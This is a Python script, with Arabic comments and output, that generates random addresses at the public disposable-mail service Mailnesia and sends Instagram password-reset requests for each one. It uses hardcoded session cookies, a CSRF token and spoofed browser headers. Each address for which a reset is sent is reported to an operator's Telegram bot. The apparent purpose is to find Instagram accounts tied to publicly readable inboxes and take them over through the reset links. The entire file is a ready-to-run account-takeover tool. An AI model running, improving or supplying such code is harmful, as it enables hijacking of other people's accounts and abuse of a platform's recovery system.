import requests
import time
import random
from colorama import *
from user_agent import generate_user_agent
init(autoreset=True)

g = Fore.GREEN # أخضر
r = Fore.RED   # أحمر
y = Fore.YELLOW # أصفر
b = Fore.BLUE  # أزرق
m = Fore.MAGENTA # بنفسجي
c = Fore.CYAN  # سماوي
w = Fore.WHITE # أبيض
token = input(f'{c}• Token : ')
print('')
ID = input(f'{c}• ID : ')

def send_telegram_message(message_text):
    try:
        url = f"https://api.telegram.org/bot{token}/sendMessage?chat_id={ID}&text={message_text}"
        requests.get(url, timeout=10)
    except requests.exceptions.RequestException as e:
        print(f"{r}[!] خطأ في إرسال رسالة التليجرام: {e}")
def reset_password_instagram(email_to_check):
    print(f"{y}[*] محاولة إرسال طلب إعادة تعيين كلمة المرور لـ: {email_to_check}")

    instagram_reset_cookies = {
        'datr': 'e3h6Z1avzNiAj2c3MJSBB2Ko',
        'ig_did': '02BE8DD9-E88B-4943-96EB-A2645020CC17',
        'mid': 'Z3p4fAABAAEa221iQo9NyIVfFvBO',
        'ig_nrcb': '1',
        'ps_l': '1',
        'ps_n': '1',
        'dpr': '2.825000047683716',
        'csrftoken': 'wXVzI5AKtIQ20EODlH2MjfEmM4vVcLe2', 
        'wd': '383x737',
    }
    instagram_reset_headers = {
        'authority': 'www.instagram.com',
        'accept': '*/*',
        'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://www.instagram.com',
        'referer': 'https://www.instagram.com/accounts/password/reset/',
        'sec-ch-prefers-color-scheme': 'dark',
        'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
        'sec-ch-ua-full-version-list': '"Chromium";v="137.0.7337.0", "Not/A)Brand";v="24.0.0.0"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-model': '"Infinix X6833B"',
        'sec-ch-ua-platform': '"Android"',
        'sec-ch-ua-platform-version': '"14.0.0"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': generate_user_agent(),
        'x-asbd-id': '359341',
        'x-csrftoken': 'wXVzI5AKtIQ20EODlH2MjfEmM4vVcLe2',
        'x-ig-app-id': '1217981644879628',
        'x-ig-www-claim': '0',
        'x-instagram-ajax': '1023296812',
        'x-requested-with': 'XMLHttpRequest',
        'x-web-session-id': 'aelyg9:9rxgda:1q2pq1',
    }
    instagram_reset_data = {
        'email_or_username': email_to_check,
        'jazoest': '22617',
    }

    try:
        response = requests.post(
            'https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/',
            cookies=instagram_reset_cookies,
            headers=instagram_reset_headers,
            data=instagram_reset_data,
            timeout=10
        ).text

        if '"status":"ok"' in response:
            print(f'{g}[✅] تم وصول الريست بنجاح لـ: {email_to_check}')
            return True
        else:
            print(f'{r}[❌] لا يوجد ريست أو فشل في إرسال الريست لـ: {email_to_check}')
            return False
    except requests.exceptions.RequestException as e:
        print(f"{r}[!] خطأ أثناء محاولة إعادة تعيين كلمة المرور لـ {email_to_check}: {e}")
        return False

def generate_custom_email_prefix():
    letters = 'abcdefghijklmnopqrstuvwxyz'
    prefix = ''.join(random.choice(letters) for _ in range(3)) #عينك هنا وتفهم
    return prefix

def mailnesia_instagram_checker():
    print(f"{m}════════════════════════════════════════════════════════════")
    print(f"{m}             بدء عملية فحص إيميلات Mailnesia/Instagram")
    print(f"{m}════════════════════════════════════════════════════════════")

    while True:
        email_prefix = generate_custom_email_prefix()
        mailnesia_email = f'{email_prefix}@mailnesia.com'
        print(f"\n{c}[i] تم توليد إيميل Mailnesia جديد: {w}{mailnesia_email}")

        mailnesia_url = f'https://mailnesia.com/mailbox/{email_prefix}'
        try:
            requests.get(mailnesia_url, headers={'User-Agent': generate_user_agent()}, timeout=10)
            print(f"{g}[i] تم تهيئة صندوق وارد Mailnesia لـ {mailnesia_email}")
        except requests.exceptions.RequestException as e:
            print(f"{r}[!] خطأ أثناء تهيئة Mailnesia لـ {mailnesia_email}: {e}")
            pass

        reset_sent = reset_password_instagram(mailnesia_email)
        if reset_sent:
            telegram_message = f"✅ تم وصول الريست بنجاح!\nالايميل: {mailnesia_email}"
            send_telegram_message(telegram_message)
        else:
            print(f"{y}[i] ما أرسل انستجرام ريسيت لهذا الإيميل: {mailnesia_email} — ما راح أرسلك للبوّت.")

        print(f"{m}════════════════════════════════════════════════════════════")
        print(f"{y}الانتظار قبل توليد وفحص إيميل جديد...")
        time.sleep(3)
if __name__ == "__main__":
    mailnesia_instagram_checker()
